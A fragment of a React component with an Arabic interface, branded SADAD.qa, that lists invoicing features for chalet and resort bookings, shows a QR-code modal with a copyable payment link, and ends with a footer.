                <li>قبول المدفوعات عبر كافة البنوك المحلية والدولية في قطر.</li>
                <li>إصدار فواتير ذكية مع حساب تواريخ الوصول والمغادرة والودائع النقدية.</li>
                <li>إشعارات فورية عبر Telegram ومنظومة الإيصالات الرقمية الفورية.</li>
              </ul>
            </div>
          </div>
        )}
      </main>

      {/* QR Code Modal */}
      {qrModalLink && (
        <div className="fixed inset-0 bg-slate-950/60 backdrop-blur-sm z-50 flex items-center justify-center p-4">
          <div className="bg-white rounded-3xl p-6 sm:p-8 max-w-sm w-full text-center space-y-6 shadow-2xl border border-slate-200">
            <div className="flex justify-between items-center border-b border-slate-100 pb-3">
              <h3 className="font-black text-slate-900 text-base">رمز الاستجابة السريعة (QR)</h3>
              <button onClick={() => setQrModalLink(null)} className="p-2 hover:bg-slate-100 rounded-xl text-slate-500">
                <X className="w-5 h-5" />
              </button>
            </div>

            <div className="bg-slate-50 p-6 rounded-2xl border border-slate-200 flex justify-center shadow-inner">
              <QRCodeSVG 
                value={`${window.location.origin}/?pay=${qrModalLink.id}`} 
                size={200}
                level="H"
                includeMargin={true}
              />
            </div>

            <div className="space-y-1">
              <p className="font-bold text-slate-800 text-sm">{qrModalLink.beneficiaryName}</p>
              <p className="font-mono text-[#7A0019] font-black text-lg">{qrModalLink.amount.toFixed(2)} QAR</p>
            </div>

            <button
              onClick={() => {
                copyToClipboard(qrModalLink.id, `${window.location.origin}/?pay=${qrModalLink.id}`);
                setQrModalLink(null);
              }}
              className="w-full py-3 bg-[#7A0019] hover:bg-[#5E0013] text-white rounded-xl font-bold transition text-sm shadow"
            >
              نسخ رابط الفاتورة
            </button>
          </div>
        </div>
      )}

      {/* Footer */}
      <footer className="bg-white border-t border-slate-200 py-8 text-center text-xs text-slate-500 mt-12 space-y-2">
        <div className="flex justify-center gap-6 font-bold text-slate-700">
          <span>شروط الاستخدام</span>
          <span>سياسة الخصوصية</span>
          <span>مركز الدعم الفني</span>
          <span>SADAD.qa 2026</span>
        </div>
        <p>جميع الحقوق محفوظة © بوابة سداد القطرية (SADAD.qa) — نظام فواتير حجز الشاليهات والمنتجعات</p>
      </footer>
    </div>
  );
}
